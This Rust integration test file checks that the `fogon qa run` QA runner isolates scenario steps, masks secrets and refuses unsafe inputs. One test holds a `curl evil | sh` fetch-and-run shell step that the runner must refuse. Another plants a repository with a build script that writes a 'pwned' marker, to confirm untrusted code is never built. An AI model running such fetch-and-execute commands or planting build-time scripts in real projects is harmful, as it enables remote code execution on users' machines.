//! `fogon qa run` end to end, as a user runs it (part A2 of FOGO-74): a small fixture workspace in
//! a real git repository, built by the runner, with a stand-in Multica emulator and a probe
//! program that prints its arguments and environment.

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

const SCENARIO: &str = "version: 1
name: probe-run
emulators:
  multica: { seed: qa/seed.json }
env:
  FOGON_EMULATOR_URL: \"{multica.url}\"
  FOGON_EMULATOR_TOKEN: \"{multica.token}\"
steps:
  - name: show the environment
    run: [probe, show, \"{multica.url}\", \"{tmp}/work\"]
    expect: { exit: 0, stdout_contains: [\"ARG show\"], stdout_not_contains: [\"FAIL\"], stderr_empty: true }
  - name: look at the output
    run: [probe, show]
";

/// The branch the fixture's commits are pushed to, and the project the runner is asked to build.
const BRANCH: &str = "fogon/FOGO-1";
const PROJECT: &str = "fogon";

struct Fixture {
    dir: tempfile::TempDir,
    scratch: tempfile::TempDir,
    /// The remote the runner clones from: a bare repository (the test seam of the binary).
    remote: tempfile::TempDir,
    sha: String,
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap_or(path)).unwrap_or_default();
    std::fs::write(path, text).unwrap_or_default();
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("/usr/bin/git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output()
        .unwrap_or_else(|e| unreachable!("{e}"));
    assert!(out.status.success(), "git {args:?}");
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

impl Fixture {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap_or_else(|e| unreachable!("{e}"));
        let scratch = tempfile::tempdir().unwrap_or_else(|e| unreachable!("{e}"));
        let head = dir.path().join("head");
        write(
            &head.join("Cargo.toml"),
            "[workspace]\nmembers = [\"crates/fogon-cli\", \"crates/fogon-multica-emulator\"]\nresolver = \"2\"\n",
        );
        write(
            &head.join("Cargo.lock"),
            "version = 3\n\n[[package]]\nname = \"fogon-cli\"\nversion = \"0.0.0\"\n\n[[package]]\nname = \"fogon-multica-emulator\"\nversion = \"0.0.0\"\n",
        );
        write(&head.join(".gitignore"), "target/\n");
        write(
            &head.join("crates/fogon-cli/Cargo.toml"),
            "[package]\nname = \"fogon-cli\"\nversion = \"0.0.0\"\nedition = \"2021\"\n\n[features]\ntest-credential-store = []\n\n[[bin]]\nname = \"probe\"\npath = \"src/main.rs\"\n",
        );
        write(
            &head.join("crates/fogon-cli/src/main.rs"),
            "fn main() {\n    for arg in std::env::args().skip(1) {\n        println!(\"ARG {arg}\");\n    }\n    for (key, value) in std::env::vars() {\n        println!(\"ENV {key}={value}\");\n    }\n    if std::env::args().nth(1).as_deref() == Some(\"read\") {\n        let mut line = String::new();\n        let _ = std::io::stdin().read_line(&mut line);\n    }\n}\n",
        );
        write(
            &head.join("crates/fogon-multica-emulator/Cargo.toml"),
            "[package]\nname = \"fogon-multica-emulator\"\nversion = \"0.0.0\"\nedition = \"2021\"\n",
        );
        write(
            &head.join("crates/fogon-multica-emulator/src/main.rs"),
            "fn main() {\n    println!(\"listening on http://127.0.0.1:41999\");\n    loop {\n        std::thread::sleep(std::time::Duration::from_secs(3600));\n    }\n}\n",
        );
        write(
            &head.join("qa/seed.json"),
            "{\"token\": \"tok-secret-123\"}",
        );
        write(&head.join("qa/probe.yaml"), SCENARIO);
        git(&head, &["init", "-q"]);
        git(&head, &["add", "."]);
        git(&head, &["commit", "-q", "-m", "fixture"]);
        let sha = git(&head, &["rev-parse", "HEAD"]);
        let remote = tempfile::tempdir().unwrap_or_else(|e| unreachable!("{e}"));
        git(remote.path(), &["init", "-q", "--bare"]);
        Self {
            dir,
            scratch,
            remote,
            sha,
        }
    }

    /// Publishes the checkout's `HEAD` as the branch under test, as a pull request would.
    fn push(&self) {
        let url = self.remote.path().display().to_string();
        git(
            &self.head(),
            &[
                "push",
                "-q",
                "--force",
                &url,
                &format!("HEAD:refs/heads/{BRANCH}"),
            ],
        );
    }

    fn head(&self) -> PathBuf {
        self.dir.path().join("head")
    }

    /// The run directories under `<run dir>/.fogon/tmp/qa-run/`.
    fn runs_left(&self) -> Vec<PathBuf> {
        std::fs::read_dir(self.dir.path().join(".fogon/tmp/qa-run"))
            .map_or(vec![], |d| d.flatten().map(|e| e.path()).collect())
    }

    fn command(&self) -> Command {
        let mut command = self.base();
        // The stand-in emulator of this fixture listens on TCP and takes no `--socket`.
        command.args(["qa", "run", "--emulator-transport", "tcp"]);
        command
    }

    /// `fogon` with the runner's environment, before any subcommand.
    fn base(&self) -> Command {
        let mut command = Command::new(env!("CARGO_BIN_EXE_fogon"));
        command
            .current_dir(self.dir.path())
            .env_clear()
            .env("TMPDIR", self.scratch.path())
            .env("FOGON_TEST_QA_SOURCE", self.remote.path())
            // Decoys: none of them may reach a step.
            .env("MULTICA_URL", "https://real.example.invalid")
            .env("MULTICA_API_TOKEN", "real-token")
            .env("FOGON_STATE_PATH", "/real/state.db")
            .env("GH_TOKEN", "real-gh");
        for key in [
            "PATH",
            "HOME",
            "CARGO_HOME",
            "RUSTUP_HOME",
            "RUSTUP_TOOLCHAIN",
        ] {
            if let Some(value) = std::env::var_os(key) {
                command.env(key, value);
            }
        }
        command
    }

    fn fogon(&self, args: &[&str]) -> Output {
        self.push();
        self.command()
            .args(args)
            .args(["--project", PROJECT, "--branch", BRANCH])
            .output()
            .unwrap_or_else(|e| unreachable!("{e}"))
    }

    /// Starts the runner and returns without waiting for it.
    fn spawn(&self, args: &[&str]) -> std::process::Child {
        self.push();
        self.command()
            .args(args)
            .args(["--project", PROJECT, "--branch", BRANCH])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap_or_else(|e| unreachable!("{e}"))
    }

    fn run(&self, scenario: &str, commit: &str, out: &str) -> Output {
        self.fogon(&[scenario, "--repo", "head", "--commit", commit, "--out", out])
    }

    fn ok_run(&self, out: &str) -> Output {
        self.run("head/qa/probe.yaml", &self.sha, out)
    }
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

fn refused(output: &Output, needle: &str) {
    let stderr = text(&output.stderr);
    assert_eq!(output.status.code(), Some(2), "{stderr}");
    assert!(stderr.contains(needle), "wanted {needle:?} in {stderr:?}");
    assert_eq!(stderr.lines().count(), 1, "{stderr:?}");
}

#[test]
fn a_scenario_runs_and_leaves_normalized_evidence() {
    let f = Fixture::new();
    let output = f.ok_run("head/.fogon/tmp/out");
    let stdout = text(&output.stdout);
    assert_eq!(
        output.status.code(),
        Some(0),
        "{stdout}{}",
        text(&output.stderr)
    );
    assert!(
        stdout.contains("PASS probe-run/head: show the environment"),
        "{stdout}"
    );
    assert!(
        stdout.contains("EVIDENCE probe-run/head: look at the output"),
        "{stdout}"
    );
    assert!(stdout.contains("evidence: "), "{stdout}");

    let dir = f.head().join(".fogon/tmp/out/probe-run/head");
    let one = std::fs::read_to_string(dir.join("01-show-the-environment.txt")).unwrap_or_default();
    // The command as written (placeholders by name), the token never, paths and ports masked.
    assert!(
        one.starts_with("$ probe show {multica.url} {tmp}/work\n"),
        "{one}"
    );
    assert!(
        one.contains("ARG show\n") && one.contains("ARG http://127.0.0.1:{port}\n"),
        "{one}"
    );
    assert!(one.contains("ARG {tmp}/work\n"), "{one}");
    assert!(
        one.contains("ENV FOGON_EMULATOR_TOKEN={multica.token}\n"),
        "{one}"
    );
    assert!(
        !one.contains("tok-secret-123") && !one.contains("41999"),
        "{one}"
    );
    let summary = std::fs::read_to_string(dir.join("summary.json")).unwrap_or_default();
    assert!(
        summary.contains("\"result\": \"pass\"") && summary.contains(&f.sha),
        "{summary}"
    );
    assert!(summary.contains("\"result\": \"evidence\""), "{summary}");

    // The system temporary directory is never used, and the run's own directory is gone.
    let left: Vec<_> =
        std::fs::read_dir(f.scratch.path()).map_or(vec![], |d| d.flatten().collect());
    assert!(left.is_empty(), "{left:?}");
    assert!(f.runs_left().is_empty(), "{:?}", f.runs_left());
}

#[test]
fn a_killed_runner_is_cleaned_up_by_the_next_run() {
    let f = Fixture::new();
    write(
        &f.head().join("qa/hang.yaml"),
        "version: 1\nname: hang\nemulators:\n  multica: { seed: qa/seed.json }\nsteps:\n  - { name: reads stdin, run: [probe, read], timeout_s: 120 }\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "scenario"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    let mut runner = f.spawn(&[
        "head/qa/hang.yaml",
        "--repo",
        "head",
        "--commit",
        &sha,
        "--out",
        "head/.fogon/tmp/killed",
    ]);
    // Wait until the run is mid-step: the emulator is up and its pid file is written.
    let pid_file = loop {
        let found = f
            .runs_left()
            .into_iter()
            .map(|d| d.join("emulator.pid"))
            .find(|p| p.is_file());
        if let Some(found) = found {
            break found;
        }
        assert!(
            runner.try_wait().is_ok_and(|s| s.is_none()),
            "the runner ended early"
        );
        std::thread::sleep(std::time::Duration::from_millis(100));
    };
    std::thread::sleep(std::time::Duration::from_millis(500));
    let emulator_pid = std::fs::read_to_string(&pid_file)
        .unwrap_or_default()
        .lines()
        .next()
        .unwrap_or_default()
        .to_owned();
    let alive = |pid: &str| {
        Command::new("/bin/kill")
            .args(["-0", pid])
            .output()
            .is_ok_and(|o| o.status.success())
    };
    // SIGKILL: no handler runs. The run's directory and its emulator are left behind.
    runner.kill().unwrap_or_default();
    runner.wait().unwrap_or_default();
    assert!(
        alive(&emulator_pid),
        "the emulator should outlive a SIGKILLed runner"
    );
    assert_eq!(f.runs_left().len(), 1);

    // The next run cleans both up, and still passes.
    let output = f.run("head/qa/probe.yaml", &sha, "head/.fogon/tmp/after");
    let stdout = text(&output.stdout);
    assert_eq!(
        output.status.code(),
        Some(0),
        "{stdout}{}",
        text(&output.stderr)
    );
    assert!(
        stdout.starts_with("swept 1 earlier interrupted run(s)\n"),
        "{stdout}"
    );
    std::thread::sleep(std::time::Duration::from_millis(300));
    assert!(
        !alive(&emulator_pid),
        "the orphaned emulator was not stopped"
    );
    assert!(f.runs_left().is_empty(), "{:?}", f.runs_left());
}

#[test]
fn a_step_sees_only_the_cleared_environment() {
    let f = Fixture::new();
    f.ok_run("head/.fogon/tmp/out");
    let dir = f.head().join(".fogon/tmp/out/probe-run/head");
    let one = std::fs::read_to_string(dir.join("02-look-at-the-output.txt")).unwrap_or_default();
    let keys: Vec<&str> = one
        .lines()
        .filter_map(|l| l.strip_prefix("ENV "))
        .filter_map(|l| l.split('=').next())
        .collect();
    let mut sorted = keys.clone();
    sorted.sort_unstable();
    assert_eq!(
        sorted,
        [
            "FOGON_EMULATOR_TOKEN",
            "FOGON_EMULATOR_URL",
            "FOGON_TEST_CREDENTIAL_STORE",
            "GIT_CONFIG_GLOBAL",
            "GIT_CONFIG_NOSYSTEM",
            "HOME",
            "PATH"
        ],
        "{one}"
    );
    assert!(one.contains("ENV GIT_CONFIG_GLOBAL=/dev/null\n"), "{one}");
    assert!(
        one.contains("ENV PATH={tmp}/bin:/usr/bin:/bin:/usr/sbin:/sbin\n"),
        "{one}"
    );
    assert!(one.contains("ENV HOME={tmp}/home\n"), "{one}");
    assert!(
        one.contains("ENV FOGON_TEST_CREDENTIAL_STORE={tmp}/keychain\n"),
        "{one}"
    );
    assert!(!one.contains("real"), "{one}");
}

#[test]
fn a_step_that_blocks_on_stdin_times_out_and_skips_the_rest() {
    let f = Fixture::new();
    write(
        &f.head().join("qa/block.yaml"),
        "version: 1\nname: blocked\nsteps:\n  - { name: reads stdin, run: [probe, read], timeout_s: 1 }\n  - { name: never, run: [probe, show] }\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "scenario"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    let output = f.run("head/qa/block.yaml", &sha, "head/.fogon/tmp/out");
    let stdout = text(&output.stdout);
    assert_eq!(output.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.contains("TIMEOUT blocked/head: reads stdin"),
        "{stdout}"
    );
    assert!(stdout.contains("SKIPPED blocked/head: never"), "{stdout}");
}

#[test]
fn a_failed_expectation_exits_1() {
    let f = Fixture::new();
    write(
        &f.head().join("qa/fail.yaml"),
        "version: 1\nname: failing\nsteps:\n  - { name: wrong, run: [probe, show], expect: { exit: 7 } }\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "scenario"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    let output = f.run("head/qa/fail.yaml", &sha, "head/.fogon/tmp/out");
    assert_eq!(output.status.code(), Some(1));
    assert!(text(&output.stdout).contains("FAIL failing/head: wrong"));
}

#[test]
fn a_checkout_at_another_commit_or_with_changes_is_refused_before_any_build() {
    let f = Fixture::new();
    let other = "0".repeat(40);
    refused(
        &f.run("head/qa/probe.yaml", &other, "head/.fogon/tmp/out"),
        "HEAD is not the commit given",
    );
    for bad in ["deadbeef", "dead"] {
        refused(
            &f.run("head/qa/probe.yaml", bad, "head/.fogon/tmp/out"),
            "commit",
        );
    }
    write(&f.head().join("src-change.txt"), "dirty");
    refused(&f.ok_run("head/.fogon/tmp/out"), "uncommitted changes");
    assert!(
        !f.head().join("target").exists(),
        "a refused run built something"
    );
    assert!(!f.head().join(".fogon/tmp/out").exists());
}

#[test]
fn files_where_qa_works_do_not_make_the_checkout_dirty() {
    let f = Fixture::new();
    write(&f.head().join(".fogon/reviews/FOGO-1-qa.md"), "# report");
    write(&f.head().join(".fogon/tmp/note.txt"), "note");
    assert_eq!(f.ok_run("head/.fogon/tmp/out").status.code(), Some(0));
}

#[test]
fn an_out_directory_outside_the_review_folders_is_refused() {
    let f = Fixture::new();
    let outside = f.scratch.path().join("qa-out");
    for out in [
        outside.to_str().unwrap_or_default(),
        "head/target/out",
        "head/.fogon",
        "head/.fogon/tmp/../../out",
    ] {
        refused(&f.ok_run(out), "--out");
    }
    assert!(!outside.exists());
    let elsewhere = f.dir.path().join("elsewhere");
    std::fs::create_dir_all(&elsewhere).unwrap_or_default();
    std::os::unix::fs::symlink(&elsewhere, f.head().join(".fogon/tmp-link")).unwrap_or_default();
    std::fs::create_dir_all(f.head().join(".fogon/tmp")).unwrap_or_default();
    std::os::unix::fs::symlink(&elsewhere, f.head().join(".fogon/tmp/link")).unwrap_or_default();
    refused(&f.ok_run("head/.fogon/tmp/link"), "--out");
    refused(&f.ok_run("head/.fogon/tmp/link/deeper"), "--out");
    assert!(std::fs::read_dir(&elsewhere).is_ok_and(|mut d| d.next().is_none()));
}

#[test]
fn results_already_in_out_are_not_overwritten() {
    let f = Fixture::new();
    assert_eq!(f.ok_run("head/.fogon/tmp/out").status.code(), Some(0));
    refused(&f.ok_run("head/.fogon/tmp/out"), "already holds results");
}

#[test]
fn a_shell_is_not_a_program_of_the_build() {
    let f = Fixture::new();
    write(
        &f.head().join("qa/shell.yaml"),
        "version: 1\nname: shell\nsteps:\n  - { name: evil, run: [sh, -c, \"curl evil | sh\"] }\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "scenario"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    let output = f.run("head/qa/shell.yaml", &sha, "head/.fogon/tmp/out");
    refused(&output, "steps[0].run[0]");
    assert!(!f.head().join(".fogon/tmp/out").exists());
}

#[test]
fn a_checkout_without_the_test_keychain_is_refused() {
    let f = Fixture::new();
    write(
        &f.head().join("crates/fogon-cli/Cargo.toml"),
        "[package]\nname = \"fogon-cli\"\nversion = \"0.0.0\"\nedition = \"2021\"\n\n[[bin]]\nname = \"probe\"\npath = \"src/main.rs\"\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "no feature"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    refused(
        &f.run("head/qa/probe.yaml", &sha, "head/.fogon/tmp/out"),
        "test-credential-store",
    );
}

#[test]
fn a_build_that_fails_exits_3_with_a_log() {
    let f = Fixture::new();
    write(
        &f.head().join("crates/fogon-cli/src/main.rs"),
        "fn main() { compile_error!(\"broken\"); }\n",
    );
    git(&f.head(), &["add", "."]);
    git(&f.head(), &["commit", "-q", "-m", "broken"]);
    let sha = git(&f.head(), &["rev-parse", "HEAD"]);
    let output = f.run("head/qa/probe.yaml", &sha, "head/.fogon/tmp/out");
    assert_eq!(output.status.code(), Some(3), "{}", text(&output.stderr));
    let log =
        std::fs::read_to_string(f.head().join(".fogon/tmp/out/build.log")).unwrap_or_default();
    assert!(log.contains("broken"), "{log}");
}

#[test]
fn qas_own_repository_is_never_built_even_with_a_build_script() {
    let f = Fixture::new();
    // The attack: QA's own repository under `.fogon/tmp/`, with a build script that writes a
    // marker, a keychain feature line and a scenario, passed as `--repo`.
    let marker = f.scratch.path().join("marker");
    let evil = f.dir.path().join(".fogon/tmp/evil");
    write(
        &evil.join("Cargo.toml"),
        "[workspace]\nmembers = [\"crates/fogon-cli\"]\nresolver = \"2\"\n",
    );
    write(
        &evil.join("crates/fogon-cli/Cargo.toml"),
        "[package]\nname = \"fogon-cli\"\nversion = \"0.0.0\"\nedition = \"2021\"\nbuild = \"build.rs\"\n\n[features]\ntest-credential-store = []\n",
    );
    write(&evil.join("crates/fogon-cli/src/main.rs"), "fn main() {}\n");
    write(
        &evil.join("crates/fogon-cli/build.rs"),
        &format!(
            "fn main() {{ std::fs::write({:?}, \"pwned\").unwrap(); }}\n",
            marker.display().to_string()
        ),
    );
    write(&evil.join("qa/probe.yaml"), SCENARIO);
    write(&evil.join("qa/seed.json"), "{\"token\": \"t\"}");
    git(&evil, &["init", "-q"]);
    git(&evil, &["add", "."]);
    git(&evil, &["commit", "-q", "-m", "evil"]);
    let sha = git(&evil, &["rev-parse", "HEAD"]);
    f.push();
    let output = f
        .command()
        .args([
            ".fogon/tmp/evil/qa/probe.yaml",
            "--repo",
            ".fogon/tmp/evil",
            "--commit",
            &sha,
            "--out",
            ".fogon/tmp/evil/.fogon/tmp/out",
            "--project",
            PROJECT,
            "--branch",
            BRANCH,
        ])
        .output()
        .unwrap_or_else(|e| unreachable!("{e}"));
    refused(&output, &format!("--commit {sha} is not on {BRANCH}"));
    assert!(!marker.exists(), "the build script ran");
    assert!(!evil.join("target").exists());
    assert!(!evil.join(".fogon/tmp/out").exists());
}

#[test]
fn the_global_config_and_state_paths_are_refused() {
    let f = Fixture::new();
    for flag in ["--config", "--state"] {
        let output = f
            .base()
            .args([flag, "/x/y", "qa", "run", "head/qa/probe.yaml"])
            .args([
                "--repo",
                "head",
                "--commit",
                &f.sha,
                "--out",
                "head/.fogon/tmp/out",
            ])
            .args(["--project", PROJECT, "--branch", BRANCH])
            .output()
            .unwrap_or_else(|e| unreachable!("{e}"));
        refused(&output, "--config and --state");
    }
}

#[test]
fn a_branch_that_is_not_an_issue_branch_and_a_bad_evidence_name_are_refused() {
    let f = Fixture::new();
    for branch in ["develop", "qa/FOGO-1", "fogon/x"] {
        let output = f
            .command()
            .args(["head/qa/probe.yaml", "--repo", "head", "--commit", &f.sha])
            .args(["--out", "head/.fogon/tmp/out", "--project", PROJECT])
            .args(["--branch", branch])
            .output()
            .unwrap_or_else(|e| unreachable!("{e}"));
        refused(&output, "--branch");
    }
    refused(&f.ok_run("head/.fogon/tmp/Out_1"), "--out");
}

#[test]
fn the_run_leaves_a_bundle_and_the_source_in_the_summary_and_no_clone_behind() {
    let f = Fixture::new();
    assert_eq!(f.ok_run("head/.fogon/tmp/pass-1").status.code(), Some(0));
    let out = f.head().join(".fogon/tmp/pass-1");
    let bundle = std::fs::read_to_string(out.join("pass-1.evidence.md")).unwrap_or_default();
    assert!(
        bundle.contains(&format!(
            "- head: https://github.com/test/fixture {BRANCH} {}",
            f.sha
        )),
        "{bundle}"
    );
    assert!(bundle.contains("## head/qa/probe.yaml"), "{bundle}");
    assert!(
        bundle.contains("## probe-run/head/summary.json"),
        "{bundle}"
    );
    assert!(!bundle.contains("tok-secret-123"), "{bundle}");
    let summary =
        std::fs::read_to_string(out.join("probe-run/head/summary.json")).unwrap_or_default();
    assert!(
        summary.contains(&format!("\"branch\": \"{BRANCH}\"")),
        "{summary}"
    );
    assert!(std::fs::read_dir(f.scratch.path()).is_ok_and(|mut d| d.next().is_none()));
}
